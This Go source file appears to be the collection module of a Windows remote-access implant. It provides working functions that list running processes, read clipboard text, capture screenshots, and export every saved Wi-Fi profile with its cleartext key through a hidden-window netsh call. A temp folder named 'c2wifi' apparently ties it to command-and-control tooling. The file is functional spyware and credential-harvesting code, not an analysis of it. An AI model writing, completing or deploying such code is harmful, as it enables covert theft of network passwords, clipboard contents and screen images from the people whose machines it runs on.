package collect

import (
	"bytes"
	"encoding/xml"
	"errors"
	"fmt"
	"image"
	"image/png"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"sort"
	"strings"
	"syscall"
	"unsafe"

	"golang.org/x/sys/windows"
)

var (
	user32 = windows.NewLazySystemDLL("user32.dll")
	gdi32  = windows.NewLazySystemDLL("gdi32.dll")

	procOpenClipboard       = user32.NewProc("OpenClipboard")
	procCloseClipboard      = user32.NewProc("CloseClipboard")
	procGetClipboardData    = user32.NewProc("GetClipboardData")
	procGetDC               = user32.NewProc("GetDC")
	procReleaseDC           = user32.NewProc("ReleaseDC")
	procGetSystemMetrics    = user32.NewProc("GetSystemMetrics")
	procCreateCompatibleDC  = gdi32.NewProc("CreateCompatibleDC")
	procCreateCompatibleBmp = gdi32.NewProc("CreateCompatibleBitmap")
	procSelectObject        = gdi32.NewProc("SelectObject")
	procBitBlt              = gdi32.NewProc("BitBlt")
	procGetDIBits           = gdi32.NewProc("GetDIBits")
	procDeleteObject        = gdi32.NewProc("DeleteObject")
	procDeleteDC            = gdi32.NewProc("DeleteDC")

	procGlobalLock   = windows.NewLazySystemDLL("kernel32.dll").NewProc("GlobalLock")
	procGlobalUnlock = windows.NewLazySystemDLL("kernel32.dll").NewProc("GlobalUnlock")
	procGlobalSize   = windows.NewLazySystemDLL("kernel32.dll").NewProc("GlobalSize")
)

// ProcessList returns a TSV snapshot of running processes.
func ProcessList() (string, error) {
	snap, err := windows.CreateToolhelp32Snapshot(windows.TH32CS_SNAPPROCESS, 0)
	if err != nil {
		return "", err
	}
	defer windows.CloseHandle(snap)
	var pe windows.ProcessEntry32
	pe.Size = uint32(unsafe.Sizeof(pe))
	if err := windows.Process32First(snap, &pe); err != nil {
		return "", err
	}
	var sb strings.Builder
	sb.WriteString("pid\tppid\tname\n")
	for {
		name := windows.UTF16ToString(pe.ExeFile[:])
		fmt.Fprintf(&sb, "%d\t%d\t%s\n", pe.ProcessID, pe.ParentProcessID, tsvField(name))
		if err := windows.Process32Next(snap, &pe); err != nil {
			break
		}
	}
	return sb.String(), nil
}

// ClipboardText returns the current clipboard text (CF_UNICODETEXT).
func ClipboardText() (string, error) {
	runtime.LockOSThread()
	defer runtime.UnlockOSThread()
	r, _, err := procOpenClipboard.Call(0)
	if r == 0 {
		return "", err
	}
	defer procCloseClipboard.Call()
	const cfUnicodeText = 13
	h, _, _ := procGetClipboardData.Call(cfUnicodeText)
	if h == 0 {
		return "", nil
	}
	p, _, _ := procGlobalLock.Call(h)
	if p == 0 {
		return "", errors.New("GlobalLock failed")
	}
	defer procGlobalUnlock.Call(h)
	size, _, _ := procGlobalSize.Call(h)
	if size < 2 {
		return "", nil
	}
	text := windows.UTF16ToString(unsafe.Slice((*uint16)(unsafe.Pointer(p)), int(size/2)))
	return text, nil
}

type wlanProfile struct {
	Name string `xml:"name"`
	MSM  struct {
		Security struct {
			AuthEncryption struct {
				Authentication string `xml:"authentication"`
				Encryption     string `xml:"encryption"`
			} `xml:"authEncryption"`
			SharedKey struct {
				KeyType     string `xml:"keyType"`
				KeyMaterial string `xml:"keyMaterial"`
			} `xml:"sharedKey"`
		} `xml:"security"`
	} `xml:"MSM"`
}

// WiFiProfiles exports every Wi-Fi profile with cleartext keys through netsh.
func WiFiProfiles() (string, error) {
	dir, err := os.MkdirTemp("", "c2wifi")
	if err != nil {
		return "", err
	}
	defer os.RemoveAll(dir)
	cmd := exec.Command("netsh", "wlan", "export", "profile", "folder="+dir, "key=clear")
	cmd.SysProcAttr = &syscall.SysProcAttr{HideWindow: true}
	out, err := cmd.CombinedOutput()
	if err != nil {
		return "", fmt.Errorf("netsh wlan export: %v (%s)", err, strings.TrimSpace(string(out)))
	}
	entries, err := os.ReadDir(dir)
	if err != nil {
		return "", err
	}
	var rows []string
	for _, e := range entries {
		if e.IsDir() || !strings.EqualFold(filepath.Ext(e.Name()), ".xml") {
			continue
		}
		raw, err := os.ReadFile(filepath.Join(dir, e.Name()))
		if err != nil {
			continue
		}
		var p wlanProfile
		if xml.Unmarshal(raw, &p) != nil || p.Name == "" {
			continue
		}
		sec := p.MSM.Security
		rows = append(rows, strings.Join([]string{
			tsvField(p.Name), tsvField(sec.AuthEncryption.Authentication), tsvField(sec.AuthEncryption.Encryption),
			tsvField(sec.SharedKey.KeyType), tsvField(sec.SharedKey.KeyMaterial),
		}, "\t"))
	}
	if len(rows) == 0 {
		return "", nil
	}
	sort.Strings(rows)
	return "ssid\tauthentication\tencryption\tkey_type\tkey_material\n" + strings.Join(rows, "\n") + "\n", nil
}

type bitmapInfoHeader struct {
	Size          uint32
	Width         int32
	Height        int32
	Planes        uint16
	BitCount      uint16
	Compression   uint32
	SizeImage     uint32
	XPelsPerMeter int32
	YPelsPerMeter int32
	ClrUsed       uint32
	ClrImportant  uint32
}

type bitmapInfo struct {
	Header bitmapInfoHeader
	Colors [1]uint32
}

// ScreenshotPNG captures the primary display as a PNG.
func ScreenshotPNG() ([]byte, error) {
	w, _, _ := procGetSystemMetrics.Call(0) // SM_CXSCREEN
	h, _, _ := procGetSystemMetrics.Call(1) // SM_CYSCREEN
	width, height := int(w), int(h)
	if width <= 0 || height <= 0 {
		return nil, errors.New("no screen metrics")
	}
	hdc, _, _ := procGetDC.Call(0)
	if hdc == 0 {
		return nil, errors.New("GetDC failed")
	}
	defer procReleaseDC.Call(0, hdc)
	memDC, _, _ := procCreateCompatibleDC.Call(hdc)
	if memDC == 0 {
		return nil, errors.New("CreateCompatibleDC failed")
	}
	defer procDeleteDC.Call(memDC)
	bmp, _, _ := procCreateCompatibleBmp.Call(hdc, w, h)
	if bmp == 0 {
		return nil, errors.New("CreateCompatibleBitmap failed")
	}
	defer procDeleteObject.Call(bmp)
	old, _, _ := procSelectObject.Call(memDC, bmp)
	if old == 0 {
		return nil, errors.New("SelectObject failed")
	}
	const srcCopy = 0x00CC0020
	if r, _, _ := procBitBlt.Call(memDC, 0, 0, w, h, hdc, 0, 0, srcCopy); r == 0 {
		procSelectObject.Call(memDC, old)
		return nil, errors.New("BitBlt failed")
	}
	// GetDIBits requires the bitmap not to be selected into a DC.
	procSelectObject.Call(memDC, old)

	bi := bitmapInfo{Header: bitmapInfoHeader{
		Size:        uint32(unsafe.Sizeof(bitmapInfoHeader{})),
		Width:       int32(width),
		Height:      -int32(height), // top-down DIB
		Planes:      1,
		BitCount:    32,
		Compression: 0, // BI_RGB
	}}
	buf := make([]byte, width*height*4)
	if r, _, _ := procGetDIBits.Call(memDC, bmp, 0, uintptr(height),
		uintptr(unsafe.Pointer(&buf[0])), uintptr(unsafe.Pointer(&bi)), 0); r == 0 {
		return nil, errors.New("GetDIBits failed")
	}
	img := image.NewNRGBA(image.Rect(0, 0, width, height))
	for i := range width * height {
		b, g, r := buf[i*4], buf[i*4+1], buf[i*4+2]
		img.Pix[i*4] = r
		img.Pix[i*4+1] = g
		img.Pix[i*4+2] = b
		img.Pix[i*4+3] = 255
	}
	var out bytes.Buffer
	if err := png.Encode(&out, img); err != nil {
		return nil, err
	}
	return out.Bytes(), nil
}
